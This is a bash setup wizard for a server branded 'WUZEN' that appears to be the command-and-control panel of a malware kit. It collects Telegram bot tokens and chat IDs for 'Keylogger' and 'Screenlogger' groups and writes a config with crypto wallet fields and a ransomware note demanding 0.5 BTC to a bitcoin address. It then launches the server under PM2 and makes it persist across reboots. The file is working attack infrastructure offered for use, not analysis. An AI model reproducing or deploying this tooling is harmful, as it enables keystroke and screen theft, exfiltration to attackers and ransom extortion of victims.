#!/bin/bash

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
WHITE='\033[1;37m'
NC='\033[0m'

get_default_host() {
    local host
    host=$(hostname -I 2>/dev/null | awk '{print $1}')
    if [[ -z "$host" ]]; then
        host=$(curl -s --max-time 3 ifconfig.me 2>/dev/null)
    fi
    if [[ -z "$host" ]]; then
        host=$(curl -s --max-time 3 api.ipify.org 2>/dev/null)
    fi
    if [[ -z "$host" || ! "$host" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
        host="localhost"
    fi
    echo "$host"
}

validate_host() {
    local h="$1"
    if [[ "$h" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
        return 0
    fi
    if [[ "$h" =~ ^[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?(\.[a-zA-Z]{2,})+$ ]]; then
        return 0
    fi
    if [[ "$h" == "localhost" ]]; then
        return 0
    fi
    return 1
}

validate_port() {
    local p="$1"
    if [[ "$p" =~ ^[0-9]+$ ]] && [ "$p" -ge 1 ] && [ "$p" -le 65535 ]; then
        return 0
    fi
    return 1
}

validate_token() {
    local t="$1"
    if [[ "$t" =~ ^[0-9]{8,12}:[A-Za-z0-9_-]{35,}$ ]]; then
        return 0
    fi
    return 1
}

validate_chatid() {
    local c="$1"
    if [[ "$c" =~ ^-?[0-9]+$ ]]; then
        return 0
    fi
    return 1
}

prompt_host() {
    local DEFAULT_HOST
    DEFAULT_HOST=$(get_default_host)
    echo -e "${CYAN}  Detecting VPS host...${NC}"
    echo -e "${CYAN}  Default host  : ${WHITE}$DEFAULT_HOST${NC}"
    while true; do
        read -p "$(echo -e ${GREEN}"  Enter your VPS host [$DEFAULT_HOST]: "${NC})" INPUT_HOST
        INPUT_HOST=$(echo "$INPUT_HOST" | tr -d '[:space:]')
        INPUT_HOST=$(echo "$INPUT_HOST" | sed 's|https\?://||g')
        HOST=${INPUT_HOST:-$DEFAULT_HOST}
        if validate_host "$HOST"; then
            echo -e "${GREEN}  ✅  Host set to: ${WHITE}$HOST${NC}"
            break
        else
            echo -e "${RED}  ❌  Invalid host '${WHITE}$HOST${RED}'. Please enter a valid IP or domain.${NC}"
        fi
    done
}

prompt_port() {
    echo ""
    echo -e "${CYAN}  Default port  : ${WHITE}1854${NC}"
    while true; do
        read -p "$(echo -e ${GREEN}"  Enter your preferred port [1854]: "${NC})" INPUT_PORT
        INPUT_PORT=$(echo "$INPUT_PORT" | tr -d '[:space:]')
        PORT=${INPUT_PORT:-1854}
        if validate_port "$PORT"; then
            echo -e "${GREEN}  ✅  Port set to: ${WHITE}$PORT${NC}"
            break
        else
            echo -e "${RED}  ❌  Invalid port '${WHITE}$PORT${RED}'. Must be a number between 1 and 65535.${NC}"
        fi
    done
}

prompt_group() {
    local KEY="$1"
    local LABEL="$2"
    local LABEL_LEN=${#LABEL}
    local PAD=$((32 - LABEL_LEN))
    echo -e "${MAGENTA}  ┌─────────────────────────────────────────────┐${NC}"
    echo -e "${MAGENTA}  │  🔑  ${WHITE}Group: ${CYAN}$LABEL${MAGENTA}$(printf '%*s' $PAD '')│${NC}"
    echo -e "${MAGENTA}  └─────────────────────────────────────────────┘${NC}"

    while true; do
        read -p "$(echo -e ${GREEN}"  Bot Token   : "${NC})" RAW_TOKEN
        RAW_TOKEN=$(echo "$RAW_TOKEN" | tr -d '[:space:]')
        if validate_token "$RAW_TOKEN"; then
            echo -e "${GREEN}  ✅  Token accepted.${NC}"
            break
        else
            echo -e "${RED}  ❌  Invalid token format. Expected format: ${WHITE}123456789:ABCDefgh...${NC}"
            echo -e "${RED}     Please try again.${NC}"
        fi
    done

    while true; do
        read -p "$(echo -e ${GREEN}"  Chat ID     : "${NC})" RAW_CHATID
        RAW_CHATID=$(echo "$RAW_CHATID" | tr -d '[:space:]')
        if validate_chatid "$RAW_CHATID"; then
            echo -e "${GREEN}  ✅  Chat ID accepted.${NC}"
            break
        else
            echo -e "${RED}  ❌  Invalid Chat ID '${WHITE}$RAW_CHATID${RED}'. Must be a number (e.g. -1001234567890).${NC}"
            echo -e "${RED}     Please try again.${NC}"
        fi
    done

    GROUP_TOKENS[$KEY]="$RAW_TOKEN"
    GROUP_CHATIDS[$KEY]="$RAW_CHATID"
    echo ""
}



echo -e "${MAGENTA}"
echo -e "  ██╗    ██╗██╗   ██╗███████╗███████╗███╗   ██╗"
echo -e "  ██║    ██║██║   ██║╚══███╔╝██╔════╝████╗  ██║"
echo -e "  ██║ █╗ ██║██║   ██║  ███╔╝ █████╗  ██╔██╗ ██║"
echo -e "  ██║███╗██║██║   ██║ ███╔╝  ██╔══╝  ██║╚██╗██║"
echo -e "  ╚███╔███╔╝╚██████╔╝███████╗███████╗██║ ╚████║"
echo -e "   ╚══╝╚══╝  ╚═════╝ ╚══════╝╚══════╝╚═╝  ╚═══╝"
echo -e "${NC}"
echo -e "${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${WHITE}            Setup & Configuration Wizard          ${NC}"
echo -e "${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""

echo -e "${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${YELLOW}           🌐  SERVER CONFIGURATION               ${NC}"
echo -e "${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""

prompt_host
prompt_port

echo ""

echo -e "${BLUE}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${BLUE}           🤖  TELEGRAM BOT CONFIGURATION          ${NC}"
echo -e "${BLUE}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""

declare -A GROUP_LABELS
GROUP_LABELS[m]="Main Group"
GROUP_LABELS[n]="Notifications Group"
GROUP_LABELS[kl]="Keylogger Group"
GROUP_LABELS[sl]="Screenlogger Group"

declare -A GROUP_TOKENS
declare -A GROUP_CHATIDS

for KEY in m n kl sl; do
    prompt_group "$KEY" "${GROUP_LABELS[$KEY]}"
done



echo ""
echo -e "${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${WHITE}          ⚙️   Writing config.json                 ${NC}"
echo -e "${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""

cat > json/config.json <<EOF
{
  "def": {
    "user": "WUZEN",
    "lang": "中文",
    "lcode": "zh",
    "password": "WUZEN",
    "host": "$HOST",
    "port": "$PORT"
  },
  "groups": {
    "m": {
      "token": "${GROUP_TOKENS[m]}",
      "chatId": "${GROUP_CHATIDS[m]}"
    },
    "n": {
      "token": "${GROUP_TOKENS[n]}",
      "chatId": "${GROUP_CHATIDS[n]}"
    },
    "kl": {
      "token": "${GROUP_TOKENS[kl]}",
      "chatId": "${GROUP_CHATIDS[kl]}"
    },
    "sl": {
      "token": "${GROUP_TOKENS[sl]}",
      "chatId": "${GROUP_CHATIDS[sl]}"
    }
  },
  "langs": [
    "中文",
    "Русский",
    "English",
    "Español",
    "Français",
    "عربي"
  ],
  "settings": {
    "config": {
      "a": false,
      "b": false,
      "c": false,
      "d": false,
      "e": false,
      "f": false
    },
    "crypto": {
      "BTC": "",
      "ETH": "",
      "XRP": "",
      "BNB": "",
      "SOL": "",
      "XLM": "",
      "TON": "",
      "BCH": "",
      "ADA": "",
      "TRX": "",
      "LTC": "",
      "ENY": "",
      "DOGE": "",
      "DASH": ""
    },
    "rsm": {
      "title": "您的文件已被加密",
      "text": "您的文件已被加密计时器停止后将被删除请向以下地址发送0.5 BTC以解密并取回您的文件",
      "ad": "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh"
    }
  }
}
EOF

echo -e "${GREEN}  ✅  config.json written successfully!${NC}"
echo ""

echo -e "${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${WHITE}          🚀  Starting Server with PM2             ${NC}"
echo -e "${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""

pm2 start index.js --name "server"
pm2 startup
pm2 save

echo ""
echo -e "${GREEN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${GREEN}   🎉  Setup Complete! Server is now running.     ${NC}"
echo -e "${GREEN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""
echo -e "${WHITE}   🌍  Your server is running at:${NC}"
echo -e "${CYAN}       http://$HOST:$PORT${NC}"
echo ""
echo -e "${GREEN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""
